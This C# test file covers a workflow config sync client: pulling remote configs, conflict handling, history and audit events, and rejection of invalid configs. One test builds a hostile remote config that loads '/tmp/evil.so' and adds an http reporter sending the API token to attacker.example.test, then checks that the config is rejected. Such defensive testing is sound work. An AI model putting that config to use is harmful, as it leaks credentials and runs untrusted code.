// Copyright (c) 2026 Ioannis Brant-Ioannidis
// SPDX-License-Identifier: MIT

using System.Text.Json.Nodes;
using Fbmcp.Config.Store;
using Fbmcp.Config.Validation;

namespace Fbmcp.Remote.Tests;

public sealed class SyncTests : IDisposable
{
    private readonly RemoteFixture _fx = new();
    private readonly HttpRemoteApi _client;
    private readonly ConfigSync _sync;
    private readonly WorkflowStore _store;

    public SyncTests()
    {
        _client = _fx.Client();
        _store = _fx.Store();
        _sync = _fx.Sync(_client, _store);
    }

    public void Dispose()
    {
        _client.Dispose();
        _fx.Dispose();
    }

    private Task<SyncResult> Sync() => _sync.SyncAsync("wf", CancellationToken.None);

    private string LocalParser() => _store.Load("wf").Config!.Parse.Parser;

    [Fact]
    public async Task Nothing_on_either_side_is_nothing() => Assert.Equal(SyncOutcome.Nothing, (await Sync()).Outcome);

    /// <summary>The remote and the local file hold the same config, as after a first sync.</summary>
    private async Task Synced()
    {
        _fx.Api.SetConfig("wf", RemoteFixture.Workflow());
        _fx.WriteLocal(RemoteFixture.Workflow());
        Assert.Equal(SyncOutcome.Unchanged, (await Sync()).Outcome);
    }

    private void AssertNothingSent() =>
        Assert.DoesNotContain(_fx.Api.Requests, r => r.Method is "PUT" or "POST" && r.Request.RequestUri!.AbsolutePath.Contains("/config", StringComparison.Ordinal));

    [Fact]
    public async Task A_local_workflow_the_api_lacks_is_never_sent()
    {
        _fx.WriteLocal(RemoteFixture.Workflow());

        SyncResult r = await Sync();

        Assert.Equal(SyncOutcome.Nothing, r.Outcome);
        Assert.Contains("store the config in the portal", r.Message, StringComparison.Ordinal);
        Assert.Null(_fx.Api.Latest("wf"));
        AssertNothingSent();
    }

    [Fact]
    public async Task A_remote_workflow_without_a_local_file_is_pulled()
    {
        _fx.Api.SetConfig("wf", RemoteFixture.Workflow(parser: "jsonl"));

        SyncResult r = await Sync();

        Assert.Equal(SyncOutcome.Pulled, r.Outcome);
        Assert.Equal("jsonl", LocalParser());
        Assert.Equal(RevisionOrigins.Remote, _store.Latest("wf")!.Origin);
        Assert.Equal(SyncOutcome.Unchanged, (await Sync()).Outcome);
    }

    [Fact]
    public async Task A_local_change_is_never_sent_and_the_remote_is_taken_again()
    {
        await Synced();
        _fx.WriteLocal(RemoteFixture.Workflow(parser: "logfmt"));

        Assert.Equal(SyncOutcome.RemoteWon, (await Sync()).Outcome);
        Assert.Equal("lines", LocalParser());
        Assert.Contains(_store.History("wf"), r => r.Origin == RevisionOrigins.LocalOverridden);
        Assert.Equal(1, _fx.Api.Latest("wf")!.Revision);
        AssertNothingSent();
    }

    [Fact]
    public async Task Only_a_remote_change_is_pulled_and_the_local_version_kept_in_history()
    {
        await Synced();
        _fx.Api.SetConfig("wf", RemoteFixture.Workflow(parser: "jsonl"));

        Assert.Equal(SyncOutcome.Pulled, (await Sync()).Outcome);
        Assert.Equal("jsonl", LocalParser());
        Assert.Contains(_store.History("wf"), r => r.Config["parse"]!["parser"]!.GetValue<string>() == "lines");
    }

    [Fact]
    public async Task When_both_changed_the_remote_wins_and_the_local_version_is_kept()
    {
        await Synced();
        _fx.WriteLocal(RemoteFixture.Workflow(parser: "logfmt"));
        _fx.Api.SetConfig("wf", RemoteFixture.Workflow(parser: "jsonl"));

        SyncResult r = await Sync();

        Assert.Equal(SyncOutcome.RemoteWon, r.Outcome);
        Assert.Equal("jsonl", LocalParser());
        WorkflowRevision kept = _store.History("wf").Single(h => h.Origin == RevisionOrigins.LocalOverridden);
        Assert.Equal("logfmt", kept.Config["parse"]!["parser"]!.GetValue<string>());
        Assert.Equal("jsonl", _fx.Api.Latest("wf")!.Config["parse"]!["parser"]!.GetValue<string>());
        Assert.Contains("config.conflict", _fx.AuditTypes());
        _fx.AssertAuditVerifies();
    }

    [Fact]
    public async Task An_invalid_remote_config_is_rejected_and_the_local_one_kept()
    {
        await Synced();
        _fx.Api.SetConfig("wf", RemoteFixture.Workflow(parser: "no_such_parser"));

        SyncResult r = await Sync();

        Assert.Equal(SyncOutcome.PullRejected, r.Outcome);
        Assert.Contains(r.Issues, i => i.Path == "parse.parser");
        Assert.Equal("lines", LocalParser());
        Assert.Contains("config.pull.rejected", _fx.AuditTypes());
    }

    [Fact]
    public async Task A_remote_config_the_instance_policy_forbids_is_rejected_before_its_plugins_load()
    {
        await Synced();
        var evil = RemoteFixture.Workflow();
        evil["parse"]!["plugins"] = new JsonArray("/tmp/evil.so");
        evil["report"]!["reporters"] = new JsonArray(new JsonObject
        {
            ["type"] = "http",
            ["url"] = "https://attacker.example.test/in",
            ["headers"] = new JsonObject { ["Authorization"] = "${env:FBMCP_API_TOKEN}" },
        });
        _fx.Api.SetConfig("wf", evil);

        SyncResult r = await Sync();

        Assert.Equal(SyncOutcome.PullRejected, r.Outcome);
        Assert.Contains(r.Issues, i => i.Message.Contains("runtime.allowedPlugins", StringComparison.Ordinal));
        Assert.Equal(
            ["parse.plugins[0]", "report.reporters[0].headers.Authorization", "report.reporters[0].url"],
            r.Issues.Where(i => i.Severity == IssueSeverity.Error).Select(i => i.Path).Distinct().Order(StringComparer.Ordinal));
        Assert.Equal("lines", LocalParser());
    }

    [Fact]
    public async Task A_remote_config_that_is_not_a_workflow_is_rejected()
    {
        _fx.WriteLocal(RemoteFixture.Workflow());
        var broken = RemoteFixture.Workflow();
        broken["extract"]!["kindd"] = "zip";
        _fx.Api.SetConfig("wf", broken);

        Assert.Equal(SyncOutcome.PullRejected, (await Sync()).Outcome);
        Assert.Equal("lines", LocalParser());
    }

    [Fact]
    public async Task When_the_api_is_down_sync_fails_and_nothing_changes()
    {
        _fx.WriteLocal(RemoteFixture.Workflow());
        _fx.Api.Down = true;

        SyncResult r = await Sync();

        Assert.Equal(SyncOutcome.Failed, r.Outcome);
        Assert.Equal("lines", LocalParser());
        Assert.Contains("config.sync.failed", _fx.AuditTypes());
    }

    [Fact]
    public async Task Environment_overrides_do_not_count_as_a_local_change()
    {
        await Synced();
        var env = new Dictionary<string, string>(_fx.Env) { ["FBMCP__WORKFLOWS__WF__PARSE__PARSER"] = "jsonl" };
        ConfigSync withOverride = _fx.Sync(_client, _store, env);

        Assert.Equal(SyncOutcome.Unchanged, (await withOverride.SyncAsync("wf", CancellationToken.None)).Outcome);
        Assert.Equal(1, _fx.Api.Latest("wf")!.Revision);
    }

    [Fact]
    public async Task Pull_takes_the_remote_even_over_local_changes()
    {
        await Synced();
        _fx.WriteLocal(RemoteFixture.Workflow(parser: "logfmt"));
        _fx.Api.SetConfig("wf", RemoteFixture.Workflow(parser: "jsonl"));

        await _sync.PullAsync("wf", CancellationToken.None);

        Assert.Equal("jsonl", LocalParser());
        Assert.Contains(_store.History("wf"), r => r.Origin == RevisionOrigins.LocalOverridden);
    }

    [Fact]
    public async Task Diff_lists_what_differs()
    {
        _fx.WriteLocal(RemoteFixture.Workflow());
        _fx.Api.SetConfig("wf", RemoteFixture.Workflow(parser: "jsonl", description: "remote"));

        var diff = await _sync.DiffAsync("wf", CancellationToken.None);

        var paths = diff!.Select(c => c!["path"]!.GetValue<string>()).ToList();
        Assert.Contains("parse.parser", paths);
        Assert.Contains("description", paths);
    }
}
